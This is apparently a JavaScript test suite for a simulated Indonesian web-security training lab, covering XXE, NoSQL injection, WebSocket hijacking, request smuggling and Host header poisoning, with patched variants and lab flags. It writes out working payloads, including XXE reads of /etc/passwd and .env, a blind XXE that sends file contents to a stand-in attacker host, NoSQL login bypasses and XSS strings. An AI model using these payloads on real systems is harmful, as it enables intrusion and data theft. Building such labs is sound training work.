// LAB Gelombang G4 (Aris perintahkan 2026-12-20): XXE, NoSQLi,
// WebSocket, request smuggling CL.TE/TE.CL, Host header — kedua
// jalur + jalan buntu + ditambal per misi, validator semua misi,
// reset persis. Parser XML/NoSQL/WebSocket/HTTP adalah model
// deterministik yang dinyatakan terbuka.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import sqlite3InitModule from '@sqlite.org/sqlite-wasm';
import { officialAdapter } from '../src/lib/lab/sqlite-adapter.ts';
import { VirtualWorld, SEED_SQL } from '../src/lib/lab/world.ts';
import { validateMission, verifyFlag } from '../src/lib/lab/mission.ts';
import { SEMUA_MISI } from '../src/lib/lab/misi.ts';
import { jumlahToolKategori } from './helpers/aritmetika.mjs';

const sqlite3 = await sqlite3InitModule();
const newWorld = (cfg) => { const db = officialAdapter(sqlite3); db.exec(SEED_SQL); return new VirtualWorld(db, cfg); };
const get = (w, url, cookies, headers) => w.handle({ method: 'GET', url, cookies, headers });
const post = (w, url, body, cookies, headers) => w.handle({ method: 'POST', url, body, cookies, headers });
const B = 'http://wirasekara.local';
const loginSari = (w) => post(w, B + '/login', 'email=sari@mail.local&sandi=kopi123').setCookies;
const flagOk = async (slug, flag) => {
  const m = SEMUA_MISI.find((x) => x.slug === slug);
  assert.ok(m, slug);
  assert.equal(await verifyFlag(flag, m.flagHash), true, slug);
};

test('validator: semua misi lolos; G4 terdaftar dinamis', () => {
  for (const m of SEMUA_MISI) assert.deepEqual(validateMission(m), [], m.slug);
  assert.equal(SEMUA_MISI.length, jumlahToolKategori('Lab Keamanan'));
  for (const slug of ['lab-xxe-impor-xml', 'lab-xxe-blind', 'lab-nosql-injection-login',
    'lab-nosql-blind-ekstraksi', 'lab-websocket-cswsh', 'lab-websocket-otorisasi-pesan',
    'lab-request-smuggling-cl-te', 'lab-request-smuggling-te-cl', 'lab-host-header-reset'])
    assert.ok(SEMUA_MISI.some((m) => m.slug === slug), slug);
});

test('XXE in-band: WAF /etc/ memaksa .env; rantai internal; jalan buntu; ditambal', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/impor-katalog-xml').status, 200);
  const internal = post(w, B + '/impor-katalog-xml',
    '<?xml version="1.0"?><!DOCTYPE katalog [<!ENTITY merek "Wirasekara">]><katalog><nama>Kopi &merek;</nama></katalog>');
  assert.match(internal.body, /Kopi Wirasekara/);
  assert.equal(w.assessment().xxeBerkas, false);
  const waf = post(w, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY x SYSTEM "file:///etc/passwd">]><katalog><nama>&x;</nama></katalog>');
  assert.equal(waf.status, 403);
  const takDikenal = post(w, B + '/impor-katalog-xml', '<katalog><nama>&hantu;</nama></katalog>');
  assert.equal(takDikenal.status, 400);
  const laughs = post(w, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY a "xxxxxxxxxx"><!ENTITY b "&a;&a;&a;">]><katalog><nama>&b;</nama></katalog>');
  assert.equal(laughs.status, 400);
  const bocor = post(w, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY x SYSTEM "file:///var/www/.env">]><katalog><nama>&x;</nama></katalog>');
  assert.equal(bocor.status, 200);
  assert.match(bocor.body, /DB_PASS/);
  assert.equal(w.assessment().xxeBerkas, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{xxe_entity_eksternal_berkas_bocor}'));
  const rantai = post(w, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY x SYSTEM "http://admin.internal.local/">]><katalog><nama>&x;</nama></katalog>');
  assert.match(rantai.body, /Panel admin internal/);
  assert.equal(w.assessment().xxeDalam, true);
  const w2 = newWorld();
  post(w2, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY x SYSTEM "file:///var/www/toko/.git/config">]><katalog><nama>&x;</nama></katalog>');
  assert.equal(w2.assessment().xxeBerkas, true);
  await flagOk('lab-xxe-impor-xml', 'FTK{xxe_entity_eksternal_berkas_bocor}');
  const t = newWorld({ ditambal: { xxe: true } });
  const tambal = post(t, B + '/impor-katalog-xml',
    '<!DOCTYPE katalog [<!ENTITY x SYSTEM "file:///var/www/.env">]><katalog><nama>&x;</nama></katalog>');
  assert.doesNotMatch(tambal.body, /DB_PASS/);
  assert.equal(t.assessment().xxeBerkas, false);
});

test('XXE blind: isi tak tampil, parameter entity ke callback; ditambal', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/impor-stok-xml').status, 200);
  const langsung = post(w, B + '/impor-stok-xml',
    '<!DOCTYPE stok [<!ENTITY x SYSTEM "file:///var/www/.env">]><stok><nama>&x;</nama></stok>');
  assert.equal(langsung.status, 200);
  assert.doesNotMatch(langsung.body, /DB_PASS/);
  assert.equal(w.assessment().xxeBlind, false);
  const oracleAda = post(w, B + '/impor-stok-xml',
    '<!DOCTYPE stok [<!ENTITY x SYSTEM "file:///var/www/.env">]><stok><nama>kopi</nama></stok>');
  const oracleTiada = post(w, B + '/impor-stok-xml',
    '<!DOCTYPE stok [<!ENTITY x SYSTEM "file:///var/www/tidak-ada.txt">]><stok><nama>kopi</nama></stok>');
  assert.notEqual(oracleAda.status, oracleTiada.status);
  const oob = post(w, B + '/impor-stok-xml',
    `<!DOCTYPE stok [ <!ENTITY % berkas SYSTEM "file:///var/www/.env"> <!ENTITY % eval "<!ENTITY &#x25; kirim SYSTEM 'http://penyerang.local/tangkap?d=%berkas;'>"> %eval; ]><stok><nama>Kopi</nama></stok>`);
  assert.equal(oob.status, 200);
  assert.doesNotMatch(oob.body, /DB_PASS/);
  assert.equal(w.assessment().xxeBlind, true);
  assert.match(get(w, B + '/callback-saya').body, /DB_PASS|penyerang/);
  await flagOk('lab-xxe-blind', 'FTK{xxe_blind_parameter_entity_callback}');
  const t = newWorld({ ditambal: { xxeBlind: true } });
  post(t, B + '/impor-stok-xml',
    `<!DOCTYPE stok [ <!ENTITY % berkas SYSTEM "file:///var/www/.env"> <!ENTITY % eval "<!ENTITY &#x25; kirim SYSTEM 'http://penyerang.local/tangkap?d=%berkas;'>"> %eval; ]><stok><nama>Kopi</nama></stok>`);
  assert.equal(t.assessment().xxeBlind, false);
});

test('NoSQLi login: WAF $ne memaksa $gt/$regex; lockout pulih; ditambal', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/masuk-nosql').status, 200);
  assert.equal(post(w, B + '/masuk-nosql', JSON.stringify({ email: 'admin@wirasekara.local', sandi: 'salah' })).status, 401);
  const waf = post(w, B + '/masuk-nosql', JSON.stringify({ email: 'admin@wirasekara.local', sandi: { $ne: null } }));
  assert.equal(waf.status, 403);
  const bypass = post(w, B + '/masuk-nosql', JSON.stringify({ email: 'admin@wirasekara.local', sandi: { $gt: '' } }));
  assert.equal(bypass.status, 200);
  assert.match(bypass.body, /admin@wirasekara\.local/);
  assert.equal(w.assessment().nosqlLogin, true);
  const w2 = newWorld();
  assert.equal(post(w2, B + '/masuk-nosql', JSON.stringify({ email: { $regex: '^admin' }, sandi: { $regex: '.*' } })).status, 200);
  assert.equal(w2.assessment().nosqlLogin, true);
  const w3 = newWorld();
  for (let i = 0; i < 5; i++) post(w3, B + '/masuk-nosql', JSON.stringify({ email: 'budi@mail.local', sandi: 'tebak' + i }));
  assert.equal(post(w3, B + '/masuk-nosql', JSON.stringify({ email: 'budi@mail.local', sandi: { $gt: '' } })).status, 429);
  for (let i = 0; i < 10; i++) get(w3, B + '/');
  assert.equal(post(w3, B + '/masuk-nosql', JSON.stringify({ email: 'budi@mail.local', sandi: { $gt: '' } })).status, 200);
  await flagOk('lab-nosql-injection-login', 'FTK{nosql_operator_login_admin}');
  const t = newWorld({ ditambal: { nosql: true } });
  assert.equal(post(t, B + '/masuk-nosql', JSON.stringify({ email: 'admin@wirasekara.local', sandi: { $gt: '' } })).status, 400);
  assert.equal(post(t, B + '/masuk-nosql', JSON.stringify({ email: 'sari@mail.local', sandi: 'kopi123' })).status, 200);
  assert.equal(t.assessment().nosqlLogin, false);
});

test('NoSQLi blind: oracle $regex berjangkar mengekstrak token; $where buntu; ditambal', async () => {
  const w = newWorld();
  const cocok = post(w, B + '/cari-pelanggan-nosql', JSON.stringify({ tokenReset: { $regex: '^TK-7' } }));
  assert.match(cocok.body, /cocok[^0-9]*1/);
  const tidak = post(w, B + '/cari-pelanggan-nosql', JSON.stringify({ tokenReset: { $regex: '^TK-8' } }));
  assert.match(tidak.body, /cocok[^0-9]*0/);
  assert.equal(w.assessment().nosqlEkstrak, false);
  assert.equal(post(w, B + '/cari-pelanggan-nosql', JSON.stringify({ $where: 'sleep(1000)' })).status, 403);
  const dalam = post(w, B + '/cari-pelanggan-nosql', JSON.stringify({ tokenReset: { $regex: '^TK-7F3K' } }));
  assert.match(dalam.body, /cocok[^0-9]*1/);
  assert.equal(w.assessment().nosqlEkstrak, true);
  await flagOk('lab-nosql-blind-ekstraksi', 'FTK{nosql_blind_regex_token_terekstrak}');
  const t = newWorld({ ditambal: { nosqlBlind: true } });
  assert.equal(post(t, B + '/cari-pelanggan-nosql', JSON.stringify({ tokenReset: { $regex: '^TK-7F3K' } })).status, 400);
  assert.equal(t.assessment().nosqlEkstrak, false);
});

test('WebSocket CSWSH: Origin asing + cookie korban; tanpa cookie buntu; ditambal', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/chat-live').status, 200);
  assert.equal(post(w, B + '/ws/handshake', '', undefined, { origin: 'http://penyerang.local' }).status, 401);
  const ck = loginSari(w);
  const sah = post(w, B + '/ws/handshake', '', ck, { origin: 'http://wirasekara.local' });
  assert.equal(sah.status, 101);
  assert.equal(w.assessment().wsCswsh, false);
  const hijack = post(w, B + '/ws/handshake', '', ck, { origin: 'http://penyerang.local' });
  assert.equal(hijack.status, 101);
  assert.match(hijack.body, /sari@mail\.local|riwayat/i);
  assert.equal(w.assessment().wsCswsh, true);
  const w2 = newWorld();
  const ck2 = loginSari(w2);
  assert.equal(post(w2, B + '/ws/handshake', '', ck2, { origin: 'null' }).status, 101);
  assert.equal(w2.assessment().wsCswsh, true);
  await flagOk('lab-websocket-cswsh', 'FTK{websocket_cswsh_origin_tak_dicek}');
  const t = newWorld({ ditambal: { websocket: true } });
  const ckT = loginSari(t);
  assert.equal(post(t, B + '/ws/handshake', '', ckT, { origin: 'http://penyerang.local' }).status, 403);
  assert.equal(post(t, B + '/ws/handshake', '', ckT, { origin: 'http://wirasekara.local' }).status, 101);
  assert.equal(t.assessment().wsCswsh, false);
});

test('WebSocket otorisasi pesan: ruang admin + samaran pengirim + pengumuman aktif; ditambal', async () => {
  const w = newWorld();
  assert.equal(post(w, B + '/ws/pesan', JSON.stringify({ ruang: 'umum', isi: 'halo' })).status, 401);
  const ck = loginSari(w);
  assert.equal(post(w, B + '/ws/pesan', JSON.stringify({ ruang: 'umum', dari: 'sari@mail.local', isi: 'halo' }), ck).status, 200);
  assert.equal(w.assessment().wsOtorisasi, false);
  assert.equal(post(w, B + '/ws/pesan', JSON.stringify({ ruang: 'umum', aksi: 'terbang', isi: 'x' }), ck).status, 400);
  const admin = post(w, B + '/ws/pesan', JSON.stringify({ ruang: 'admin-ops', dari: 'sari@mail.local', isi: 'laporan?' }), ck);
  assert.equal(admin.status, 200);
  assert.match(admin.body, /admin-ops|margin|internal/i);
  assert.equal(w.assessment().wsOtorisasi, true);
  const w2 = newWorld();
  const ck2 = loginSari(w2);
  post(w2, B + '/ws/pesan', JSON.stringify({ ruang: 'umum', dari: 'admin@wirasekara.local', isi: 'promo palsu' }), ck2);
  assert.equal(w2.assessment().wsOtorisasi, true);
  assert.equal(post(w, B + '/ws/pesan', JSON.stringify({ aksi: 'umumkan', isi: '<script>alert(1)</script>' }), ck).status, 400);
  post(w, B + '/ws/pesan', JSON.stringify({ aksi: 'umumkan', isi: '<img src=x onerror=alert(1)>' }), ck);
  assert.equal(w.assessment().wsPengumumanAktif, true);
  await flagOk('lab-websocket-otorisasi-pesan', 'FTK{websocket_pesan_tanpa_otorisasi}');
  const t = newWorld({ ditambal: { websocketPesan: true } });
  const ckT = loginSari(t);
  assert.equal(post(t, B + '/ws/pesan', JSON.stringify({ ruang: 'admin-ops', isi: 'x' }), ckT).status, 403);
  const samaran = post(t, B + '/ws/pesan', JSON.stringify({ ruang: 'umum', dari: 'admin@wirasekara.local', isi: 'promo' }), ckT);
  assert.doesNotMatch(samaran.body, /dari admin@wirasekara/);
  assert.equal(t.assessment().wsOtorisasi, false);
});

const selundupanAdmin = 'GET /admin/pengguna HTTP/1.1\r\nHost: wirasekara.local\r\n\r\n';

test('Smuggling CL.TE: TE polos diblokir WAF, tersamar lolos; korban berikutnya; ditambal', async () => {
  const w = newWorld();
  const panel = get(w, B + '/router-panel');
  assert.equal(panel.status, 200);
  assert.match(panel.body, /front-end/i);
  assert.match(panel.body, /back-end/i);
  const body = '0\r\n\r\n' + selundupanAdmin;
  const polos = post(w, B + '/router/cl-te', body, undefined,
    { 'content-length': String(body.length), 'transfer-encoding': 'chunked' });
  assert.equal(polos.status, 403);
  const salahChunk = post(w, B + '/router/cl-te', 'zz\r\nabc\r\n0\r\n\r\n', undefined,
    { 'content-length': '15', 'transfer-encoding': 'xchunked' });
  assert.equal(salahChunk.status, 400);
  assert.equal(w.assessment().smugglingClTe, false);
  const ok = post(w, B + '/router/cl-te', body, undefined,
    { 'content-length': String(body.length), 'transfer-encoding': 'xchunked' });
  assert.equal(ok.status, 200);
  assert.match(ok.body, /front-end/i);
  assert.match(ok.body, /back-end/i);
  assert.equal(w.assessment().smugglingClTe, false);
  const korban = get(w, B + '/router/korban?antre=cl-te');
  assert.equal(korban.status, 200);
  assert.match(korban.body, /admin|korban/i);
  assert.equal(w.assessment().smugglingClTe, true);
  await flagOk('lab-request-smuggling-cl-te', 'FTK{smuggling_cl_te_dua_parser}');
  const t = newWorld({ ditambal: { smugglingClTe: true } });
  assert.equal(post(t, B + '/router/cl-te', body, undefined,
    { 'content-length': String(body.length), 'transfer-encoding': 'xchunked' }).status, 400);
  get(t, B + '/router/korban?antre=cl-te');
  assert.equal(t.assessment().smugglingClTe, false);
});

test('Smuggling TE.CL: front TE back CL menyisakan selundupan; /admin diblokir WAF; ditambal', async () => {
  const tangkap = 'POST /tangkap HTTP/1.1\r\nHost: wirasekara.local\r\nContent-Length: 200\r\n\r\n';
  const buatBody = (isi) => isi.length.toString(16) + '\r\n' + isi + '\r\n0\r\n\r\n';
  const w = newWorld();
  const bodyAdmin = buatBody(selundupanAdmin);
  const waf = post(w, B + '/router/te-cl', bodyAdmin, undefined,
    { 'content-length': String(bodyAdmin.indexOf('\r\n') + 2), 'transfer-encoding': 'chunked' });
  assert.equal(waf.status, 403);
  const body = buatBody(tangkap);
  const ok = post(w, B + '/router/te-cl', body, undefined,
    { 'content-length': String(body.indexOf('\r\n') + 2), 'transfer-encoding': 'chunked' });
  assert.equal(ok.status, 200);
  assert.match(ok.body, /front-end/i);
  assert.match(ok.body, /back-end/i);
  const korban = get(w, B + '/router/korban?antre=te-cl');
  assert.match(korban.body, /tertangkap|korban|cookie/i);
  assert.equal(w.assessment().smugglingTeCl, true);
  const w2 = newWorld();
  const tanpaTe = post(w2, B + '/router/te-cl', 'halo', undefined, { 'content-length': '4' });
  assert.equal(tanpaTe.status, 200);
  get(w2, B + '/router/korban?antre=te-cl');
  assert.equal(w2.assessment().smugglingTeCl, false);
  await flagOk('lab-request-smuggling-te-cl', 'FTK{smuggling_te_cl_antrean_bersama}');
  const t = newWorld({ ditambal: { smugglingTeCl: true } });
  assert.equal(post(t, B + '/router/te-cl', body, undefined,
    { 'content-length': String(body.indexOf('\r\n') + 2), 'transfer-encoding': 'chunked' }).status, 400);
  get(t, B + '/router/korban?antre=te-cl');
  assert.equal(t.assessment().smugglingTeCl, false);
});

test('Host header: Host polos 421, X-Forwarded-Host meracuni reset; rantai cache; ditambal', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/lupa-sandi-host').status, 200);
  const polos = post(w, B + '/lupa-sandi-host', 'email=budi@mail.local', undefined, { host: 'penyerang.local' });
  assert.equal(polos.status, 421);
  assert.equal(w.assessment().hostHeader, false);
  const generik = post(w, B + '/lupa-sandi-host', 'email=hantu@mail.local', undefined,
    { host: 'wirasekara.local', 'x-forwarded-host': 'penyerang.local' });
  assert.equal(generik.status, 200);
  assert.equal(w.assessment().hostHeader, false);
  const racun = post(w, B + '/lupa-sandi-host', 'email=budi@mail.local', undefined,
    { host: 'wirasekara.local', 'x-forwarded-host': 'penyerang.local' });
  assert.equal(racun.status, 200);
  assert.match(racun.body, /penyerang\.local/);
  assert.equal(w.assessment().hostHeader, true);
  const w2 = newWorld();
  post(w2, B + '/lupa-sandi-host', 'email=budi@mail.local', undefined,
    { host: 'wirasekara.local@penyerang.local' });
  assert.equal(w2.assessment().hostHeader, true);
  get(w, B + '/promo-host', undefined, { 'x-forwarded-host': 'penyerang.local' });
  const korbanCache = get(w, B + '/promo-host');
  assert.match(korbanCache.body, /penyerang\.local/);
  assert.equal(w.assessment().hostHeaderDalam, true);
  await flagOk('lab-host-header-reset', 'FTK{host_header_reset_teracuni}');
  const t = newWorld({ ditambal: { hostHeader: true } });
  const tambal = post(t, B + '/lupa-sandi-host', 'email=budi@mail.local', undefined,
    { host: 'wirasekara.local', 'x-forwarded-host': 'penyerang.local' });
  assert.doesNotMatch(tambal.body, /penyerang\.local\/reset/);
  assert.equal(t.assessment().hostHeader, false);
});

test('reset persis: dunia baru identik sesudah serangan G4', () => {
  const a = newWorld();
  const sidikAwal = a.fingerprint();
  post(a, B + '/impor-katalog-xml', '<!DOCTYPE katalog [<!ENTITY x SYSTEM "file:///var/www/.env">]><katalog><nama>&x;</nama></katalog>');
  post(a, B + '/masuk-nosql', JSON.stringify({ email: 'admin@wirasekara.local', sandi: { $gt: '' } }));
  const b = newWorld();
  assert.equal(b.fingerprint(), sidikAwal);
  assert.equal(b.assessment().xxeBerkas, false);
  assert.equal(b.assessment().nosqlLogin, false);
});
